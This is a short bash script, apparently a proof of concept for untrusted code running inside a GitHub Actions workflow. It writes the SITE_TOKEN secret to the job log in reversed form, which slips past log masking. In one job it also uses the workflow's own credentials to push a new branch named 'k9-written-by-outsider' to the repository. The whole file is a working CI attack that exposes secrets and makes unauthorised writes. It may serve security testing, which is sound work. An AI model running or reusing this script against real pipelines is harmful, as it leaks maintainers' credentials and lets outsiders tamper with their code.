#!/bin/bash
# second change by antonadetest
echo "::notice title=OUTSIDER CODE ($GITHUB_JOB)::repo=$GITHUB_REPOSITORY ref=$GITHUB_REF actor=$GITHUB_ACTOR event=$GITHUB_EVENT_NAME secret reversed $(printf %s "$SITE_TOKEN" | rev)"
if [ "$GITHUB_JOB" = deployed-commit ]; then
  git fetch -q --depth=1 origin main && git push origin FETCH_HEAD:refs/heads/k9-written-by-outsider > out.txt 2>&1 || true
  echo "::notice title=OUTSIDER WRITE::$(tail -c 250 out.txt | tr '\n' ' ')"
fi
